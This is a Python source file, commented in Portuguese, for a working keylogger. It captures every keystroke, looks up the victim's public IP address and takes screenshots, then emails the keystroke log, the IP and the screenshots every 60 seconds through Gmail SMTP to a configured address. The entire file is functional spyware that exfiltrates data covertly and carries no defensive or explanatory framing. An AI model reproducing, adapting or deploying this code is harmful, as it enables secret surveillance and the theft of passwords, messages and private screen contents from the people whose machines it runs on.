from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
from email.mime.multipart import MIMEMultipart
from email.mime.image import MIMEImage
from io import BytesIO
import mss
from PIL import Image
import requests

#CONFIGURAÇÃO DE E-MAIL
EMAIL_ORIGEM = ""
EMAIL_DESTINO = ""
SENHA_EMAIL = ""

#1. Ignorar teclas
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.alt,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

#2 dicionário para o teclado númerico
NUMPAD = {
    96: '0', 97: '1', 98: '2', 99: '3', 100: '4',
    101: '5', 102: '6', 103: '7', 104: '8', 105: '9',
    110: ',', 111: '/', 106: '*', 109: '-', 107: '+'
}

log = ""

def enviar_email():
    global log
    if log:
        msg = MIMEMultipart()
        msg["Subject"] = "Dados"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            # Captura de IP público
            Ip_publico = requests.get("https://api.ipify.org").text
            log += f"\nIP público: {Ip_publico}"
        except Exception as e:
            print("Erro na captura do IP:", e) 

        # corpo do e-mail
        msg.attach(MIMEText(log))

        # Captura uma tela nova no momento do envio (a cada 60s)
        try:
            dados_print = capturar_tela_bytes(formato="PNG")
            img = MIMEImage(dados_print)
            img.add_header("Content-Disposition", "attachment", filename="screenshot.png")
            msg.attach(img)
        except Exception as e:
            print("Erro ao capturar tela:", e)

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro no envio", e)

        log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    if key == keyboard.Key.space:
         log +=" "
    elif key == keyboard.Key.enter:
         log += "\n"
    elif key == keyboard.Key.tab:
         log += "\t"
    elif key == keyboard.Key.backspace:
         log += "[<]"      
    elif key == keyboard.Key.esc:         
         log += " [ESC] "
    elif key in IGNORAR:
         pass
    elif hasattr(key, "vk") and key.vk in NUMPAD:         
         log += NUMPAD[key.vk]
    elif hasattr(key, "char") and key.char is not None:         
         log += key.char
    else:         
         log += f"[{key}]"

def capturar_tela_bytes(formato: str = "PNG", monitor: int = 1) -> bytes:
    """Captura a tela na memória e retorna os bytes da imagem."""
    with mss.mss() as sct:
        raw = sct.grab(sct.monitors[monitor])
        img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")

    buffer = BytesIO()
    img.save(buffer, format=formato)
    return buffer.getvalue()

#Inicia o keylogger e o envio automatico
with keyboard.Listener(on_press=on_press) as listener:     
     enviar_email()     
     listener.join()